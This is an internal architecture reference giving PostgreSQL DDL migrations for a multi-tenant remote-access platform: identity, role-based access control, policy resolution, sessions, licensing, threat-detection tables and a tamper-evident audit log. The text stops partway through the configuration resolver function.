---
title: "Schema Reference — Applied DDL"
volume: "Volume 6 — Database Design"
status: Approved
version: 1.0
owner: Platform Architecture
updated: 2026-07-29
classification: Internal
---

# Schema Reference — Applied DDL

> The normative schema, extracted from the working migrations.

| | |
|---|---|
| **Volume** | Volume 6 — Database Design |
| **Status** | Approved |
| **Version** | 1.0 |
| **Owner** | Platform Architecture |
| **Last updated** | 2026-07-29 |

---


This is the applied schema. It is not illustrative — these migrations run against
PostgreSQL and are verified by 88 database tests.


## `20260729000100_core.sql`

```sql
-- ============================================================================
-- CITADEL — 0100 CORE
-- Tenancy, identity, RBAC (both axes), policy engine, estate, sessions.
-- Target: Supabase / PostgreSQL 15+
-- ============================================================================

create extension if not exists pgcrypto;
create extension if not exists citext;

create schema if not exists citadel;
set search_path = citadel, public;

-- ---------------------------------------------------------------- enums ----
do $$ begin
  create type os_family     as enum ('windows','linux','macos');
  create type host_state    as enum ('unknown','healthy','degraded','draining','maintenance','offline');
  create type principal_kind as enum ('user','group','service_account');
  create type session_state as enum ('connecting','active','disconnected','ended');
  create type scope_kind    as enum ('system','access_role','group','user','device','network','host_pool');
  create type effect_t      as enum ('allow','deny');
  create type risk_t        as enum ('normal','sensitive','critical');
  create type merge_t       as enum ('override','most_restrictive','union','intersection');
exception when duplicate_object then null; end $$;

-- --------------------------------------------------------------- tenancy ---
create table tenant (
  id            uuid primary key default gen_random_uuid(),
  slug          text not null unique,
  display_name  text not null,
  parent_id     uuid references tenant(id),
  branding      jsonb not null default '{}',
  status        text not null default 'active'
                check (status in ('active','trial','suspended','archived')),
  created_at    timestamptz not null default now()
);

-- Every request sets this; RLS reads it.
create or replace function current_tenant() returns uuid language sql stable as $$
  select nullif(current_setting('citadel.tenant_id', true), '')::uuid;
$$;

create or replace function current_principal() returns uuid language sql stable as $$
  select nullif(current_setting('citadel.principal_id', true), '')::uuid;
$$;

create or replace function is_service_role() returns boolean language sql stable as $$
  select coalesce(current_setting('citadel.service_role', true) = 'on', false);
$$;

-- -------------------------------------------------------------- identity ---
create table directory_source (
  id             uuid primary key default gen_random_uuid(),
  tenant_id      uuid not null references tenant(id) on delete cascade,
  kind           text not null check (kind in
                   ('local','active_directory','entra_id','okta','ldap','saml','oidc','google')),
  name           text not null,
  config         jsonb not null default '{}',
  secret_ref     text,
  sync_enabled   boolean not null default true,
  last_sync_at   timestamptz,
  unique (tenant_id, name)
);

create table principal (
  id            uuid primary key default gen_random_uuid(),
  tenant_id     uuid not null references tenant(id) on delete cascade,
  source_id     uuid references directory_source(id) on delete set null,
  kind          principal_kind not null default 'user',
  external_id   text,
  upn           citext,
  sam_account   text,
  display_name  text not null,
  email         citext,
  attributes    jsonb not null default '{}',
  enabled       boolean not null default true,
  created_at    timestamptz not null default now(),
  updated_at    timestamptz not null default now()
);
create unique index principal_ext_idx on principal (tenant_id, source_id, external_id)
  where external_id is not null;
create index principal_attr_gin on principal using gin (attributes jsonb_path_ops);
create index principal_upn_idx  on principal (tenant_id, upn);

create table principal_membership (
  member_id uuid not null references principal(id) on delete cascade,
  group_id  uuid not null references principal(id) on delete cascade,
  primary key (member_id, group_id),
  check (member_id <> group_id)
);

create table mfa_enrollment (
  id           uuid primary key default gen_random_uuid(),
  principal_id uuid not null references principal(id) on delete cascade,
  method       text not null check (method in ('totp','sms','email','webauthn','push')),
  label        text,
  secret_ref   text not null,
  confirmed_at timestamptz,
  revoked_at   timestamptz
);

-- ------------------------------------------------- RBAC axis A: end users --
create table access_role (
  id          uuid primary key default gen_random_uuid(),
  tenant_id   uuid not null references tenant(id) on delete cascade,
  name        text not null,
  description text,
  parent_id   uuid references access_role(id),
  priority    integer not null default 100,
  is_builtin  boolean not null default false,
  enabled     boolean not null default true,
  created_at  timestamptz not null default now(),
  unique (tenant_id, name)
);

create table access_role_assignment (
  id            uuid primary key default gen_random_uuid(),
  role_id       uuid not null references access_role(id) on delete cascade,
  principal_id  uuid not null references principal(id) on delete cascade,
  valid_from    timestamptz not null default now(),
  valid_until   timestamptz,
  granted_by    uuid references principal(id),
  justification text,
  unique (role_id, principal_id, valid_from)
);
create index ara_principal_idx on access_role_assignment (principal_id);

create table access_role_rule (
  id         uuid primary key default gen_random_uuid(),
  role_id    uuid not null references access_role(id) on delete cascade,
  expression jsonb not null,
  enabled    boolean not null default true
);

-- ------------------------------------------------- RBAC axis B: admins -----
create table permission (
  key         text primary key,
  category    text not null,
  description text not null,
  risk        risk_t not null default 'normal'
);

create table admin_role (
  id         uuid primary key default gen_random_uuid(),
  tenant_id  uuid not null references tenant(id) on delete cascade,
  name       text not null,
  description text,
  is_builtin boolean not null default false,
  unique (tenant_id, name)
);

create table admin_role_permission (
  role_id        uuid not null references admin_role(id) on delete cascade,
  permission_key text not null references permission(key) on delete cascade,
  effect         effect_t not null default 'allow',
  primary key (role_id, permission_key)
);

create table admin_role_assignment (
  id           uuid primary key default gen_random_uuid(),
  role_id      uuid not null references admin_role(id) on delete cascade,
  principal_id uuid not null references principal(id) on delete cascade,
  scope_kind   text not null default 'tenant'
               check (scope_kind in ('tenant','site','host_pool','ou','access_role')),
  scope_id     uuid,
  valid_from   timestamptz not null default now(),
  valid_until  timestamptz,
  granted_by   uuid references principal(id)
);
create index adm_assign_idx on admin_role_assignment (principal_id);

create table change_approval (
  id             uuid primary key default gen_random_uuid(),
  tenant_id      uuid not null references tenant(id) on delete cascade,
  requested_by   uuid not null references principal(id),
  permission_key text not null references permission(key),
  payload        jsonb not null,
  justification  text not null,
  state          text not null default 'pending'
                 check (state in ('pending','approved','rejected','expired','applied')),
  decided_by     uuid references principal(id),
  decided_at     timestamptz,
  decision_note  text,
  expires_at     timestamptz not null default now() + interval '24 hours',
  created_at     timestamptz not null default now(),
  -- separation of duties, enforced by the database
  constraint no_self_approval check (decided_by is null or decided_by <> requested_by)
);

-- ---------------------------------------------------- config / policy ------
create table setting_definition (
  key            text primary key,
  category       text not null,
  data_type      text not null check (data_type in
                   ('bool','int','string','enum','duration','list','json')),
  default_value  jsonb not null,
  constraints    jsonb not null default '{}',
  merge_strategy merge_t not null default 'override',
  description    text not null,
  os_scope       os_family[] not null default '{windows,linux,macos}'
);

create table setting_binding (
  id          uuid primary key default gen_random_uuid(),
  tenant_id   uuid not null references tenant(id) on delete cascade,
  setting_key text not null references setting_definition(key) on delete cascade,
  scope_kind  scope_kind not null,
  scope_id    uuid,
  value       jsonb not null,
  locked      boolean not null default false,
  condition   jsonb,
  set_by      uuid references principal(id),
  reason      text,
  created_at  timestamptz not null default now(),
  updated_at  timestamptz not null default now(),
  constraint scope_id_required check (scope_kind = 'system' or scope_id is not null)
);
create unique index setting_binding_uq
  on setting_binding (tenant_id, setting_key, scope_kind, coalesce(scope_id,'00000000-0000-0000-0000-000000000000'::uuid));
create index setting_binding_lookup on setting_binding (tenant_id, scope_kind, scope_id);

create table setting_binding_history (
  id          bigserial primary key,
  binding_id  uuid,
  tenant_id   uuid not null,
  setting_key text not null,
  scope_kind  scope_kind not null,
  scope_id    uuid,
  old_value   jsonb,
  new_value   jsonb,
  operation   text not null check (operation in ('create','update','delete')),
  changed_by  uuid,
  reason      text,
  changed_at  timestamptz not null default now()
);
create index sbh_time_idx on setting_binding_history (tenant_id, changed_at desc);

create or replace function fn_binding_history() returns trigger
language plpgsql as $$
begin
  insert into setting_binding_history
    (binding_id, tenant_id, setting_key, scope_kind, scope_id,
     old_value, new_value, operation, changed_by, reason)
  values (coalesce(new.id, old.id),
          coalesce(new.tenant_id, old.tenant_id),
          coalesce(new.setting_key, old.setting_key),
          coalesce(new.scope_kind, old.scope_kind),
          coalesce(new.scope_id, old.scope_id),
          case when tg_op = 'INSERT' then null else old.value end,
          case when tg_op = 'DELETE' then null else new.value end,
          case tg_op when 'INSERT' then 'create'
                     when 'UPDATE' then 'update'
                     else 'delete' end,
          coalesce(new.set_by, old.set_by),
          coalesce(new.reason, old.reason));
  return coalesce(new, old);
end $$;

create trigger trg_binding_history
  after insert or update or delete on setting_binding
  for each row execute function fn_binding_history();

create table policy_snapshot (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  version      integer not null,
  label        text,
  payload      jsonb not null,
  content_hash text not null,
  created_by   uuid references principal(id),
  created_at   timestamptz not null default now(),
  unique (tenant_id, version)
);

-- ----------------------------------------------------------- estate --------
create table site (
  id        uuid primary key default gen_random_uuid(),
  tenant_id uuid not null references tenant(id) on delete cascade,
  name      text not null,
  region    text,
  unique (tenant_id, name)
);

create table host_pool (
  id          uuid primary key default gen_random_uuid(),
  tenant_id   uuid not null references tenant(id) on delete cascade,
  site_id     uuid references site(id) on delete set null,
  name        text not null,
  lb_strategy text not null default 'least_loaded'
              check (lb_strategy in ('least_loaded','round_robin','weighted','affinity')),
  autoscale   jsonb not null default '{}',
  drain_mode  boolean not null default false,
  unique (tenant_id, name)
);

create table host (
  id             uuid primary key default gen_random_uuid(),
  tenant_id      uuid not null references tenant(id) on delete cascade,
  pool_id        uuid references host_pool(id) on delete set null,
  hostname       text not null,
  fqdn           text,
  os_family      os_family not null default 'windows',
  os_version     text,
  -- platform detail powering cross-OS support
  kernel         text,
  arch           text default 'x86_64',
  distro         text,
  agent_version  text,
  capabilities   jsonb not null default '{}',
  state          host_state not null default 'unknown',
  health_score   smallint check (health_score between 0 and 100),
  last_heartbeat timestamptz,
  enrolled_at    timestamptz not null default now(),
  unique (tenant_id, hostname)
);
create index host_pool_state_idx on host (pool_id, state);
create index host_os_idx on host (tenant_id, os_family);

create table application (
  id         uuid primary key default gen_random_uuid(),
  tenant_id  uuid not null references tenant(id) on delete cascade,
  name       text not null,
  kind       text not null default 'desktop_app'
             check (kind in ('desktop_app','full_desktop','web_app','browser_isolated')),
  os_family  os_family not null default 'windows',
  path       text,
  arguments  text,
  working_dir text,
  icon_ref   text,
  version    text,
  pool_id    uuid references host_pool(id) on delete set null,
  enabled    boolean not null default true,
  unique (tenant_id, name)
);

create table application_grant (
  id             uuid primary key default gen_random_uuid(),
  application_id uuid not null references application(id) on delete cascade,
  subject_kind   text not null check (subject_kind in ('access_role','principal')),
  subject_id     uuid not null,
  effect         effect_t not null default 'allow',
  valid_until    timestamptz,
  unique (application_id, subject_kind, subject_id)
);

create table device (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  fingerprint  text not null,
  friendly_name text,
  platform     text,
  first_seen_at timestamptz not null default now(),
  last_seen_at timestamptz,
  trust_state  text not null default 'unknown'
               check (trust_state in ('unknown','trusted','blocked')),
  enrolled_by  uuid references principal(id),
  unique (tenant_id, fingerprint)
);

create table device_binding (
  device_id    uuid not null references device(id) on delete cascade,
  principal_id uuid not null references principal(id) on delete cascade,
  primary key (device_id, principal_id)
);

-- ---------------------------------------------------------- sessions -------
create table session (
  id             uuid primary key default gen_random_uuid(),
  tenant_id      uuid not null references tenant(id) on delete cascade,
  principal_id   uuid not null references principal(id),
  host_id        uuid references host(id),
  pool_id        uuid references host_pool(id),
  device_id      uuid references device(id),
  client_kind    text not null check (client_kind in
                   ('html5','rdp','native_win','native_mac','native_linux','ios','android','webapp','api','ssh','vnc')),
  client_version text,
  protocol       text,
  source_ip      inet not null,
  source_asn     integer,
  source_isp     text,
  geo_country    char(2),
  geo_region     text,
  geo_city       text,
  effective_config jsonb not null default '{}',
  applied_roles  uuid[] not null default '{}',
  risk_score     smallint,
  mfa_method     text,
  started_at     timestamptz not null default now(),
  ended_at       timestamptz,
  end_reason     text check (end_reason in
                   ('logoff','disconnect','idle_timeout','max_duration','admin_kill',
                    'policy_violation','host_failure','network_loss')),
  state          session_state not null default 'active',
  reconnect_count integer not null default 0,
  recording_ref  text
);
create index session_live_idx on session (tenant_id, state) where state in ('active','disconnected');
create index session_user_time on session (principal_id, started_at desc);
create index session_host_time on session (host_id, started_at desc);

create table session_summary (
  session_id    uuid primary key references session(id) on delete cascade,
  duration_s    integer, active_s integer, idle_s integer,
  bytes_in bigint, bytes_out bigint,
  avg_rtt_ms numeric(8,2), p95_rtt_ms numeric(8,2),
  avg_fps numeric(5,2), freeze_events integer,
  peak_cpu_pct numeric(5,2), peak_ram_mb integer,
  logon_duration_ms integer, dex_score smallint,
  apps_launched integer, files_in integer, files_out integer,
  print_jobs integer, pages_printed integer
);

create table session_metric (
  session_id uuid not null references session(id) on delete cascade,
  ts         timestamptz not null default now(),
  rtt_ms     numeric(8,2), fps numeric(5,2),
  cpu_pct    numeric(5,2), ram_mb integer,
  bw_in_kbps integer, bw_out_kbps integer,
  primary key (session_id, ts)
);

create table session_application (
  id             bigserial primary key,
  session_id     uuid not null references session(id) on delete cascade,
  application_id uuid references application(id),
  process_name   text,
  launched_at    timestamptz not null default now(),
  exited_at      timestamptz,
  exit_code      integer
);
create index session_app_idx on session_application (session_id);

```


## `20260729000200_modules.sql`

```sql
-- ============================================================================
-- CITADEL — 0200 MODULES
-- Licensing, MSP billing, local server users (Windows/Linux/macOS),
-- AI threat engine, audit chain, remote support.
-- ============================================================================
set search_path = citadel, public;

-- ==========================================================================
-- LICENSING
-- ==========================================================================
create table license_edition (
  key         text primary key,             -- desktop | web_mobile | enterprise | ultimate
  name        text not null,
  rank        smallint not null,
  modules     text[] not null,
  list_price_usd numeric(10,2) not null default 0
);

create table license (
  id            uuid primary key default gen_random_uuid(),
  tenant_id     uuid not null references tenant(id) on delete cascade,
  license_key   text not null unique,
  edition       text not null references license_edition(key),
  model         text not null check (model in ('perpetual','subscription','trial')),
  seats         integer not null check (seats > 0),
  concurrent    boolean not null default true,
  modules       text[] not null default '{}',
  valid_from    date not null default current_date,
  valid_until   date,
  support_until date,
  state         text not null default 'active'
                check (state in ('active','trial','expired','support-expiring','unsupported','revoked')),
  enforcement   text not null default 'soft' check (enforcement in ('soft','hard','monitor')),
  offline_grace_days integer not null default 30,
  issued_by     uuid references principal(id),
  issued_at     timestamptz not null default now(),
  revoked_at    timestamptz,
  revoke_reason text
);
create index license_tenant_idx on license (tenant_id, state);

-- Which physical hosts a licence is bound to
create table license_activation (
  id            uuid primary key default gen_random_uuid(),
  license_id    uuid not null references license(id) on delete cascade,
  host_id       uuid references host(id) on delete set null,
  fingerprint   text not null,
  activated_at  timestamptz not null default now(),
  last_seen_at  timestamptz,
  released_at   timestamptz,
  unique (license_id, fingerprint)
);

-- Point-in-time seat consumption, for the optimiser and true-up
create table license_usage (
  id          bigserial primary key,
  license_id  uuid not null references license(id) on delete cascade,
  ts          timestamptz not null default now(),
  concurrent_seats integer not null,
  named_seats integer not null default 0
);
create index license_usage_idx on license_usage (license_id, ts desc);

-- MSP commercial layer
create table subscription_plan (
  id            uuid primary key default gen_random_uuid(),
  tenant_id     uuid not null references tenant(id) on delete cascade,
  edition       text not null references license_edition(key),
  seats         integer not null,
  unit_price_usd numeric(10,2) not null,
  mrr_usd       numeric(10,2) generated always as (seats * unit_price_usd) stored,
  currency      char(3) not null default 'USD',
  renews_on     date,
  state         text not null default 'active'
                check (state in ('active','trial','past_due','suspended','cancelled')),
  created_at    timestamptz not null default now()
);

create table invoice (
  id          uuid primary key default gen_random_uuid(),
  tenant_id   uuid not null references tenant(id) on delete cascade,
  number      text not null unique,
  period_start date not null,
  period_end   date not null,
  amount_usd  numeric(12,2) not null,
  state       text not null default 'draft'
              check (state in ('draft','sent','paid','overdue','void')),
  due_on      date,
  paid_at     timestamptz
);

-- ==========================================================================
-- LOCAL SERVER USERS — cross-platform (Windows / Linux / macOS)
-- ==========================================================================
create table local_user (
  id             uuid primary key default gen_random_uuid(),
  tenant_id      uuid not null references tenant(id) on delete cascade,
  host_id        uuid references host(id) on delete cascade,
  pool_id        uuid references host_pool(id) on delete cascade,
  os_family      os_family not null,
  username       text not null,
  full_name      text,
  -- OS-specific identity
  uid_number     integer,                      -- linux/macos
  gid_number     integer,                      -- linux/macos
  sid            text,                         -- windows
  home_dir       text,
  login_shell    text,                         -- linux/macos, e.g. /bin/bash
  primary_group  text not null,
  extra_groups   text[] not null default '{}',
  -- Citadel binding
  access_role_id uuid references access_role(id) on delete set null,
  mfa_required   boolean not null default true,
  -- credential handling (never store the secret here)
  secret_ref     text,                         -- vault pointer
  password_set_at timestamptz,
  rotate_days    integer not null default 90,
  must_change    boolean not null default false,
  -- lifecycle
  state          text not null default 'enabled'
                 check (state in ('pending','enabled','disabled','locked','deleted')),
  expires_on     date,
  last_logon_at  timestamptz,
  failed_logons  integer not null default 0,
  created_by     uuid references principal(id),
  created_at     timestamptz not null default now(),
  updated_at     timestamptz not null default now(),
  constraint target_required check (host_id is not null or pool_id is not null)
);
create unique index local_user_uq on local_user (tenant_id, host_id, username)
  where host_id is not null and state <> 'deleted';
create index local_user_host_idx on local_user (host_id, state);
create index local_user_stale_idx on local_user (tenant_id, password_set_at);

-- Password age, computed not stored
create or replace function local_user_password_age_days(u local_user)
returns integer language sql stable as $$
  select case when u.password_set_at is null then null
              else extract(day from now() - u.password_set_at)::int end;
$$;

-- Provisioning jobs: the agent polls these and reports back
create table provisioning_job (
  id            uuid primary key default gen_random_uuid(),
  tenant_id     uuid not null references tenant(id) on delete cascade,
  host_id       uuid not null references host(id) on delete cascade,
  local_user_id uuid references local_user(id) on delete cascade,
  operation     text not null check (operation in
                  ('create_user','delete_user','enable_user','disable_user',
                   'reset_password','add_group','remove_group','set_expiry','rotate_password')),
  os_family     os_family not null,
  -- rendered, OS-appropriate command set (audit + reproducibility)
  plan          jsonb not null default '[]',
  payload       jsonb not null default '{}',
  state         text not null default 'queued'
                check (state in ('queued','dispatched','running','succeeded','failed','cancelled')),
  attempts      integer not null default 0,
  last_error    text,
  result        jsonb,
  requested_by  uuid references principal(id),
  created_at    timestamptz not null default now(),
  dispatched_at timestamptz,
  completed_at  timestamptz
);
create index provjob_poll_idx on provisioning_job (host_id, state, created_at);

-- Naming/policy template applied at provisioning time
create table provisioning_template (
  id             uuid primary key default gen_random_uuid(),
  tenant_id      uuid not null references tenant(id) on delete cascade,
  name           text not null,
  username_pattern text not null default '{type}_{name}{nn}',
  default_group_windows text not null default 'Remote Desktop Users',
  default_group_linux   text not null default 'citadel-users',
  default_group_macos   text not null default 'staff',
  default_shell  text not null default '/bin/bash',
  password_length integer not null default 20,
  rotate_days    integer not null default 90,
  default_expiry_days integer not null default 90,
  require_approval_groups text[] not null default
    '{Administrators,wheel,sudo,admin,root}',
  unique (tenant_id, name)
);

-- ==========================================================================
-- AI THREAT ENGINE
-- ==========================================================================
create table threat_engine (
  id          uuid primary key default gen_random_uuid(),
  tenant_id   uuid not null references tenant(id) on delete cascade,
  kind        text not null check (kind in ('signature','iprep','behavioral','autoresponse')),
  enabled     boolean not null default true,
  threshold   smallint not null default 70 check (threshold between 0 and 100),
  action_at_threshold text not null default 'stepup_mfa'
              check (action_at_threshold in ('alert','stepup_mfa','terminate','isolate_host')),
  suppression_minutes integer not null default 15,
  model_version text,
  last_sync_at timestamptz,
  config      jsonb not null default '{}',
  unique (tenant_id, kind)
);

-- Signature corpus (YARA-style / IOC)
create table threat_signature (
  id          uuid primary key default gen_random_uuid(),
  sig_id      text not null unique,          -- SIG-4471
  name        text not null,
  category    text not null,                 -- credential_theft | ransomware | lolbin | webshell
  os_family   os_family[] not null default '{windows,linux,macos}',
  severity    text not null check (severity in ('low','medium','high','critical')),
  pattern     jsonb not null,                -- {process, parent, cmdline_regex, file_hash...}
  mitre       text[] not null default '{}',
  enabled     boolean not null default true,
  source      text not null default 'citadel',
  updated_at  timestamptz not null default now()
);
create index threat_sig_cat_idx on threat_signature (category) where enabled;

-- Public hacker / malicious IP reputation
create table ip_reputation (
  id          bigserial primary key,
  cidr        cidr not null,
  score       smallint not null check (score between 0 and 100),
  categories  text[] not null default '{}',  -- tor, botnet_c2, scanner, bruteforce, vpn, datacenter
  source      text not null,                 -- abuseipdb | spamhaus | tor_exit | citadel_telemetry
  first_seen  timestamptz not null default now(),
  last_seen   timestamptz not null default now(),
  expires_at  timestamptz,
  unique (cidr, source)
);
create index ip_rep_cidr_idx on ip_reputation using gist (cidr inet_ops);
create index ip_rep_score_idx on ip_reputation (score desc);

-- Local allow/deny, tenant-scoped, may propagate across tenants (herd immunity)
create table ip_blocklist (
  id          uuid primary key default gen_random_uuid(),
  tenant_id   uuid references tenant(id) on delete cascade,  -- null = global
  cidr        cidr not null,
  effect      effect_t not null default 'deny',
  reason      text,
  score       smallint,
  hits        bigint not null default 0,
  added_by    uuid references principal(id),
  source      text not null default 'manual',
  expires_at  timestamptz,
  created_at  timestamptz not null default now()
);
create index ip_block_lookup on ip_blocklist using gist (cidr inet_ops);

-- Per-user behavioural baseline (UEBA)
create table behavior_baseline (
  principal_id  uuid primary key references principal(id) on delete cascade,
  tenant_id     uuid not null references tenant(id) on delete cascade,
  samples       integer not null default 0,
  logon_hour_mean numeric(5,2),
  logon_hour_std  numeric(5,2),
  countries     jsonb not null default '{}',   -- {"IN":0.96,"AE":0.04}
  app_mix       jsonb not null default '{}',
  session_minutes_mean numeric(8,2),
  session_minutes_std  numeric(8,2),
  egress_bytes_p95 bigint,
  device_fingerprints text[] not null default '{}',
  model_version text,
  updated_at    timestamptz not null default now()
);

create table threat_detection (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  engine       text not null check (engine in ('signature','iprep','behavioral','fusion')),
  severity     text not null check (severity in ('low','medium','high','critical')),
  name         text not null,
  subject      text,
  principal_id uuid references principal(id) on delete set null,
  session_id   uuid references session(id) on delete set null,
  host_id      uuid references host(id) on delete set null,
  source_ip    inet,
  confidence   smallint not null check (confidence between 0 and 100),
  -- fused scoring: contribution per engine
  signals      jsonb not null default '[]',
  fused_score  smallint not null default 0,
  signature_id text references threat_signature(sig_id),
  mitre        text[] not null default '{}',
  auto_action  text,
  state        text not null default 'open'
               check (state in ('open','monitoring','contained','blocked','resolved','false_positive')),
  detected_at  timestamptz not null default now(),
  resolved_at  timestamptz,
  resolved_by  uuid references principal(id)
);
create index detection_time_idx on threat_detection (tenant_id, detected_at desc);
create index detection_state_idx on threat_detection (tenant_id, state) where state <> 'resolved';

create table threat_response (
  id           uuid primary key default gen_random_uuid(),
  detection_id uuid not null references threat_detection(id) on delete cascade,
  action       text not null,
  target       text,
  automated    boolean not null default true,
  reversible   boolean not null default true,
  reverted_at  timestamptz,
  executed_at  timestamptz not null default now(),
  latency_ms   integer,
  result       jsonb
);

-- ==========================================================================
-- AUDIT — hash-chained, append-only
-- ==========================================================================
create table audit_event (
  seq          bigint not null,
  tenant_id    uuid not null references tenant(id) on delete cascade,
  id           uuid not null default gen_random_uuid(),
  ts           timestamptz not null default now(),
  category     text not null,
  action       text not null,
  outcome      text not null check (outcome in ('success','failure','blocked','denied','pending','error')),
  severity     text not null default 'info'
               check (severity in ('debug','info','notice','warning','error','critical')),
  actor        jsonb not null default '{}',
  target       jsonb not null default '{}',
  source       jsonb not null default '{}',
  context      jsonb not null default '{}',
  policy       jsonb not null default '{}',
  data         jsonb not null default '{}',
  prev_hash    text not null,
  hash         text not null,
  primary key (tenant_id, seq)
);
create index audit_time_idx on audit_event (tenant_id, ts desc);
create index audit_action_idx on audit_event (tenant_id, action, ts desc);
create index audit_actor_idx on audit_event using gin (actor jsonb_path_ops);

-- Append-only enforcement: no UPDATE, no DELETE, ever.
create or replace function fn_audit_immutable() returns trigger
language plpgsql as $$
begin
  raise exception 'audit_event is append-only (attempted %)', tg_op
    using errcode = 'insufficient_privilege';
end $$;

create trigger trg_audit_no_update before update on audit_event
  for each row execute function fn_audit_immutable();
create trigger trg_audit_no_delete before delete on audit_event
  for each row execute function fn_audit_immutable();

create table audit_anchor (
  id             bigserial primary key,
  tenant_id      uuid not null references tenant(id) on delete cascade,
  sequence_start bigint not null,
  sequence_end   bigint not null,
  chain_hash     text not null,
  event_count    integer not null,
  signed_at      timestamptz not null default now(),
  signature      text
);

create table retention_policy (
  id         uuid primary key default gen_random_uuid(),
  tenant_id  uuid not null references tenant(id) on delete cascade,
  stream     text not null check (stream in ('audit','telemetry','recording')),
  retain_days integer not null,
  legal_hold boolean not null default false,
  archive_target text,
  unique (tenant_id, stream)
);

-- ==========================================================================
-- REMOTE SUPPORT
-- ==========================================================================
create table support_computer (
  id          uuid primary key default gen_random_uuid(),
  tenant_id   uuid not null references tenant(id) on delete cascade,
  name        text not null,
  group_name  text,
  os_family   os_family not null default 'windows',
  mode        text not null default 'unattended' check (mode in ('attended','unattended')),
  mac_address macaddr,
  wol_enabled boolean not null default true,
  state       text not null default 'offline' check (state in ('online','offline','asleep')),
  last_seen_at timestamptz,
  unique (tenant_id, name)
);

create table support_session (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  computer_id  uuid references support_computer(id) on delete set null,
  agent_id     uuid references principal(id),
  mode         text not null check (mode in ('attended','unattended')),
  join_code    text,
  consent_given boolean not null default false,
  recording_ref text,
  started_at   timestamptz not null default now(),
  ended_at     timestamptz
);

```


## `20260729000300_functions.sql`

```sql
-- ============================================================================
-- CITADEL — 0300 FUNCTIONS
-- Policy resolution, RBAC checks, cross-OS provisioning planner,
-- threat fusion, audit chain append.
-- ============================================================================
set search_path = citadel, public;

-- ==========================================================================
-- Rule evaluator for dynamic role membership
-- ==========================================================================
create or replace function eval_rule(expr jsonb, attrs jsonb)
returns boolean language sql immutable as $$
  select case
    when expr is null then false
    when expr ? 'all' then not exists (
      select 1 from jsonb_array_elements(expr->'all') c where not eval_rule(c, attrs))
    when expr ? 'any' then exists (
      select 1 from jsonb_array_elements(expr->'any') c where eval_rule(c, attrs))
    when expr ? 'not' then not eval_rule(expr->'not', attrs)
    when expr->>'op' = 'eq'     then attrs->>(expr->>'attr') = expr->>'value'
    when expr->>'op' = 'ne'     then attrs->>(expr->>'attr') is distinct from expr->>'value'
    when expr->>'op' = 'in'     then (attrs->>(expr->>'attr')) in (
                                       select jsonb_array_elements_text(expr->'value'))
    when expr->>'op' = 'exists' then attrs ? (expr->>'attr')
    when expr->>'op' = 'prefix' then attrs->>(expr->>'attr') like (expr->>'value') || '%'
    else false
  end;
$$;

-- ==========================================================================
-- Effective end-user roles: static + group + dynamic rule + inherited
-- ==========================================================================
create or replace function effective_roles(p_principal uuid)
returns table (role_id uuid, role_name text, priority integer, via text)
language sql stable as $$
  with recursive direct as (
    select ar.id, ar.name, ar.priority, ar.parent_id, 'assignment'::text as via
      from access_role_assignment a
      join access_role ar on ar.id = a.role_id and ar.enabled
     where a.principal_id = p_principal
       and a.valid_from <= now()
       and (a.valid_until is null or a.valid_until > now())
    union
    select ar.id, ar.name, ar.priority, ar.parent_id, 'group'
      from principal_membership pm
      join access_role_assignment a on a.principal_id = pm.group_id
      join access_role ar on ar.id = a.role_id and ar.enabled
     where pm.member_id = p_principal
       and a.valid_from <= now()
       and (a.valid_until is null or a.valid_until > now())
    union
    select ar.id, ar.name, ar.priority, ar.parent_id, 'rule'
      from access_role_rule r
      join access_role ar on ar.id = r.role_id and ar.enabled
      join principal p on p.id = p_principal
     where r.enabled and eval_rule(r.expression, p.attributes)
  ), expanded as (
    select id, name, priority, parent_id, via from direct
    union
    select ar.id, ar.name, ar.priority, ar.parent_id, 'inherited'
      from expanded e
      join access_role ar on ar.id = e.parent_id and ar.enabled
  )
  select distinct on (id) id, name, priority, via
    from expanded order by id, priority desc;
$$;

-- ==========================================================================
-- THE RESOLVER — effective config with full provenance
-- ==========================================================================
create or replace function resolve_config(
  p_tenant    uuid,
  p_principal uuid,
  p_device    uuid    default null,
  p_country   char(2) default null,
  p_os        os_family default null
)
returns table (
  setting_key text,
  value       jsonb,
  scope_kind  text,
  scope_id    uuid,
  locked      boolean,
  provenance  jsonb
) language sql stable as $$
  with roles as (select role_id, priority from effective_roles(p_principal)),
  groups as (select group_id from principal_membership where member_id = p_principal),
  candidates as (
    select b.*,
           case b.scope_kind
             when 'system'      then 10
             when 'access_role' then 20
             when 'group'       then 30
             when 'user'        then 40
             when 'device'      then 50
             when 'network'     then 60
             else 0 end as scope_rank,
           coalesce(r.priority, 0) as role_priority
      from setting_binding b
      left join roles r on b.scope_kind = 'access_role' and b.scope_id = r.role_id
     where b.tenant_id = p_tenant
       and ( b.scope_kind = 'system'
          or (b.scope_kind = 'access_role' and b.scope_id in (select role_id from roles))
          or (b.scope_kind = 'group'       and b.scope_id in (select group_id from groups))
          or (b.scope_kind = 'user'        and b.scope_id = p_principal)
          or (b.scope_kind = 'device'      and b.scope_id = p_device))
       and ( b.condition is null
          or p_country is null
          or b.condition->>'country' is null
          or b.condition->>'country' = p_country )
  ),
  locked_floor as (
    select c.setting_key, max(c.scope_rank) filter (where c.locked) as locked_rank
      from candidates c group by c.setting_key
  ),
  winner as (
    select distinct on (c.setting_key)
           c.setting_key, c.value, c.scope_kind::text, c.scope_id, c.locked
      from candidates c
      left join locked_floor lf on lf.setting_key = c.setting_key
     where lf.locked_rank is null or c.scope_rank <= lf.locked_rank or c.locked
     order by c.setting_key, c.locked desc, c.scope_rank desc,
              c.role_priority desc, c.created_at desc
  )
  select sd.key,
         coalesce(w.value, sd.default_value),
         coalesce(w.scope_kind, 'default'),
         w.scope_id,
         coalesce(w.locked, false),
         jsonb_build_object(
           'default', sd.default_value,
           'merge_strategy', sd.merge_strategy,
           'os_scope', to_jsonb(sd.os_scope),
           'chain', coalesce((
             select jsonb_agg(jsonb_build_object(
                      'scope', c2.scope_kind, 'scope_id', c2.scope_id,
                      'value', c2.value, 'locked', c2.locked,
                      'applied', (w.scope_kind is not null
                                  and c2.scope_kind::text = w.scope_kind
                                  and c2.scope_id is not distinct from w.scope_id))
                    order by c2.scope_rank)
               from candidates c2 where c2.setting_key = sd.key), '[]'::jsonb))
    from setting_definition sd
